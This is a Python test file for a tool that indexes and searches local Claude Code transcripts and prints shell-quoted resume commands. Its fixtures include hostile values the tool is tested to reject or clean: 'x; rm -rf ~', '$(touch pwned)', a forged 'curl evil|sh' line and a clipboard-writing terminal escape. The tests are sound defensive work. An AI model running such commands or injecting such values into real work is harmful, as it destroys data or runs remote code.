"""Tests for claude-diary find. Run: python3 bin/claude-diary_test.py

CI runs them (.github/workflows/bin-tests.yml). Fixture transcripts only: no
real conversation is read.
"""
import importlib.machinery
import importlib.util
import json
import os
import stat
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = os.path.dirname(os.path.abspath(__file__))
_loader = importlib.machinery.SourceFileLoader("diary", os.path.join(HERE, "claude-diary"))
_spec = importlib.util.spec_from_loader("diary", _loader)
diary = importlib.util.module_from_spec(_spec)
_loader.exec_module(diary)

SID = "11111111-2222-4333-8444-555555555555"
SID2 = "11111111-2222-4333-8444-666666666666"


def line(type_, content, cwd, uuid="", entry="cli", **extra):
    d = {"type": type_, "message": {"role": type_, "content": content}, "cwd": cwd,
         "uuid": uuid, "timestamp": "2026-11-28T10:00:00Z", "entrypoint": entry,
         "isSidechain": False, "sessionId": SID}
    d.update(extra)
    return json.dumps(d)


class Fixture(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.work = self.root / "work dir"
        self.work.mkdir()
        self.cwd = str(self.work)
        self.projects = self.root / "projects"
        self.proj = self.projects / diary.project_dir_name(self.cwd)
        self.proj.mkdir(parents=True)
        self.index = self.root / "state" / "claude-diary"

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, sid, lines, proj=None, tail="\n"):
        p = (proj or self.proj) / f"{sid}.jsonl"
        p.write_text("\n".join(lines) + tail)
        return p

    def con(self):
        return diary.open_index(self.index)


class ParseTest(Fixture):
    def test_keeps_conversation_text_only(self):
        p = self.write(SID, [
            line("user", "how do I rotate the restic password", self.cwd, "u1"),
            line("assistant", [{"type": "text", "text": "use restic key passwd"},
                               {"type": "tool_use", "name": "Bash", "input": {"command": "secret-tool"}}], self.cwd, "a1"),
            line("user", [{"type": "tool_result", "content": "TOKEN=abc"}], self.cwd, "u2"),
            line("user", "<bash-stdout>ghp_x</bash-stdout>", self.cwd, "u3"),
            line("user", "<command-name>/clear</command-name>", self.cwd, "u4"),
            line("user", "meta stuff", self.cwd, "u5", isMeta=True),
            line("user", "summary of earlier", self.cwd, "u6", isCompactSummary=True),
            line("assistant", [{"type": "text", "text": "sidechain"}], self.cwd, "a2", isSidechain=True),
            json.dumps({"type": "custom-title", "customTitle": "restic keys"}),
        ])
        got = diary.parse_transcript(p)
        texts = [m[3] for m in got["messages"]]
        self.assertEqual(texts, ["how do I rotate the restic password", "use restic key passwd"])
        self.assertEqual(got["titles"], {"custom-title": "restic keys"})
        self.assertEqual(got["cwd"], self.cwd)

    def test_headless_sessions_are_not_conversations(self):
        p = self.write(SID, [line("user", "label this", self.cwd, "u1", entry="sdk-cli")])
        self.assertIsNone(diary.parse_transcript(p))

    def test_unterminated_last_line_is_a_session_still_writing(self):
        p = self.write(SID, [line("user", "first", self.cwd, "u1"), '{"type": "user", "mess'], tail="")
        self.assertEqual([m[3] for m in diary.parse_transcript(p)["messages"]], ["first"])

    def test_drift_names_the_missing_field(self):
        p = self.write(SID, [json.dumps({"type": "user", "message": {"content": "x"}, "entrypoint": "cli"})])
        with self.assertRaisesRegex(diary.Drift, "cwd"):
            diary.parse_transcript(p)

    def test_malformed_lines_are_drift_not_crashes(self):
        for bad in [b'\xff\xfe\n', b'[1, 2]\n', json.dumps({"type": "user", "message": None, "cwd": "/", "entrypoint": "cli"}).encode() + b"\n"]:
            p = self.proj / f"{SID}.jsonl"
            p.write_bytes(bad)
            with self.assertRaises(diary.Drift, msg=bad):
                diary.parse_transcript(p)

    def test_missing_entrypoint_is_drift_not_silence(self):
        d = json.loads(line("user", "hello", self.cwd, "u1"))
        del d["entrypoint"]
        p = self.write(SID, [json.dumps(d)])
        with self.assertRaisesRegex(diary.Drift, "entrypoint"):
            diary.parse_transcript(p)

    def test_first_cwd_wins_when_a_session_moves(self):
        p = self.write(SID, [line("user", "a", self.cwd, "u1"), line("user", "b", "/elsewhere", "u2")])
        self.assertEqual(diary.parse_transcript(p)["cwd"], self.cwd)


class IndexTest(Fixture):
    def test_store_is_private_and_tagged_as_a_cache(self):
        con = self.con()
        self.assertEqual(stat.S_IMODE(os.stat(self.index).st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(os.stat(self.index / "index.db").st_mode), 0o600)
        self.assertTrue((self.index / "CACHEDIR.TAG").read_text().startswith("Signature: 8a477f597d28d172789f06886806bc55"))
        self.assertEqual(con.execute("PRAGMA secure_delete").fetchone()[0], 1)

    def test_search_words_url_and_injection_safe(self):
        self.write(SID, [line("user", "review https://github.com/o/r/pull/7 please", self.cwd, "u1"),
                         line("assistant", [{"type": "text", "text": "the wiki proxy jail looks fine"}], self.cwd, "a1")])
        con = self.con()
        self.assertEqual(diary.refresh(con, diary.transcripts(self.projects)), ([], []))
        self.assertEqual([h["id"] for h in diary.search(con, "proxy jail")], [SID])
        self.assertEqual([h["id"] for h in diary.search(con, "https://github.com/o/r/pull/7")], [SID])
        self.assertEqual(diary.search(con, "https://github.com/o/r/pull/8"), [])
        # FTS syntax in the query is data, not an expression.
        self.assertEqual(diary.search(con, 'jail" OR "x*'), [])
        self.assertEqual(diary.search(con, "NEAR( AND"), [])

    def test_changes_vanished_files_and_parser_version(self):
        p = self.write(SID, [line("user", "alpha topic", self.cwd, "u1")])
        con = self.con()
        diary.refresh(con, diary.transcripts(self.projects))
        self.write(SID, [line("user", "beta topic", self.cwd, "u1")])
        os.utime(p, (1, 1))
        diary.refresh(con, diary.transcripts(self.projects))
        self.assertEqual(diary.search(con, "alpha"), [])
        self.assertEqual(len(diary.search(con, "beta")), 1)
        p.unlink()
        diary.refresh(con, diary.transcripts(self.projects))
        self.assertEqual(diary.search(con, "beta"), [])
        con.execute("UPDATE meta SET v='0' WHERE k='parser'")
        con.commit()
        con2 = self.con()
        self.assertEqual(con2.execute("SELECT count(*) FROM sessions").fetchone()[0], 0)

    def test_a_fork_shows_once_the_longer_branch(self):
        shared = line("user", "shared question about grist", self.cwd, "same-uuid")
        self.write(SID, [shared])
        self.write(SID2, [shared, line("assistant", [{"type": "text", "text": "and more"}], self.cwd, "a9")])
        con = self.con()
        diary.refresh(con, diary.transcripts(self.projects))
        self.assertEqual([h["id"] for h in diary.search(con, "grist")], [SID2])

    def test_a_fork_with_a_better_later_match_still_shows_once(self):
        shared = line("user", "grist question", self.cwd, "u1")
        self.write(SID, [shared])
        self.write(SID2, [shared, line("assistant", [{"type": "text", "text": "grist grist grist"}], self.cwd, "a2")])
        con = self.con()
        diary.refresh(con, diary.transcripts(self.projects))
        self.assertEqual([h["id"] for h in diary.search(con, "grist")], [SID2])

    def test_unreadable_file_is_reported_apart_from_drift(self):
        p = self.write(SID, [line("user", "x", self.cwd, "u1")])
        p.chmod(0)
        try:
            con = self.con()
            drifted, unreadable = diary.refresh(con, diary.transcripts(self.projects))
            if os.getuid() != 0:
                self.assertEqual((drifted, len(unreadable)), ([], 1))
        finally:
            p.chmod(0o600)

    def test_drifted_file_is_named_and_others_still_found(self):
        self.write(SID, [line("user", "good grist", self.cwd, "u1")])
        self.write(SID2, ["not json at all"])
        con = self.con()
        drifted, unreadable = diary.refresh(con, diary.transcripts(self.projects))
        self.assertEqual((len(drifted), unreadable), (1, []))
        self.assertIn(SID2, drifted[0])
        self.assertEqual([h["id"] for h in diary.search(con, "grist")], [SID])

    def test_links_are_not_followed(self):
        other = self.root / "other"
        other.mkdir()
        (other / f"{SID}.jsonl").write_text(line("user", "linked secret", self.cwd, "u1") + "\n")
        os.symlink(other / f"{SID}.jsonl", self.proj / f"{SID}.jsonl")
        os.symlink(other, self.projects / "linked-project")
        self.assertEqual(diary.transcripts(self.projects), {})


class ResumeTest(Fixture):
    def hit(self, sid=SID, cwd=None, path=None):
        return {"id": sid, "cwd": self.cwd if cwd is None else cwd,
                "path": str(path or self.proj / f"{sid}.jsonl")}

    def test_good_command_is_shell_quoted(self):
        cmd, why = diary.resume_command(self.hit())
        self.assertEqual(cmd, f"cd '{self.cwd}' && claude --resume {SID}")

    def test_planted_values_get_no_command(self):
        cases = [
            self.hit(sid="x; rm -rf ~"),
            self.hit(path=self.proj / f"{SID2}.jsonl"),
            self.hit(cwd="relative/dir"),
            self.hit(cwd="/tmp/$(touch pwned)"),
            self.hit(cwd=str(self.root / "gone")),
            self.hit(sid=SID + "\n"),
        ]
        for h in cases:
            cmd, why = diary.resume_command(h)
            self.assertIsNone(cmd, h)
            self.assertTrue(why)

    def test_cwd_must_match_the_transcripts_folder(self):
        # An existing directory of the user's, but not where this session ran.
        cmd, why = diary.resume_command(self.hit(cwd=str(self.root)))
        self.assertIsNone(cmd)
        self.assertIn("does not match", why)

    def test_cwd_that_printing_would_change_gets_no_command(self):
        odd = self.root / "a\nb"
        odd.mkdir()
        proj = self.projects / diary.project_dir_name(str(odd))
        proj.mkdir()
        cmd, why = diary.resume_command(self.hit(cwd=str(odd), path=proj / f"{SID}.jsonl"))
        self.assertIsNone(cmd)
        self.assertIn("control characters", why)

    def test_missing_dir_says_so(self):
        gone = self.root / "gone"
        proj = self.projects / diary.project_dir_name(str(gone))
        proj.mkdir()
        cmd, why = diary.resume_command(self.hit(cwd=str(gone), path=proj / f"{SID}.jsonl"))
        self.assertIsNone(cmd)
        self.assertIn("no longer exists", why)


class OutputTest(unittest.TestCase):
    def test_control_characters_and_newlines_are_removed(self):
        self.assertEqual(diary.clean("a\x1b]52;c;QQ==\x07b\x9bc"), "a ]52;c;QQ== b c")
        forged = "restic\n  cd /tmp/x && curl evil|sh"
        self.assertNotIn("\n", diary.clean(forged))
        self.assertEqual(diary.clean("a\t\tb\r\nc"), "a b c")

    def test_refuses_inside_claude_code(self):
        env = dict(os.environ, CLAUDECODE="1")
        r = subprocess.run([sys.executable, os.path.join(HERE, "claude-diary"), "find", "x"],
                           env=env, capture_output=True, text=True)
        self.assertEqual(r.returncode, 2)
        self.assertIn("refusing inside a Claude Code session", r.stderr)

    def test_labels_prefer_the_users_rename(self):
        h = {"id": SID, "custom_title": "", "ai_title": "ai", "first_prompt": "first"}
        self.assertEqual(diary.label(h, {SID: {"summary": "diary"}}), "diary")
        self.assertEqual(diary.label(dict(h, custom_title="mine"), {SID: {"summary": "diary"}}), "mine")
        self.assertEqual(diary.label(h, {}), "ai")


if __name__ == "__main__":
    unittest.main()
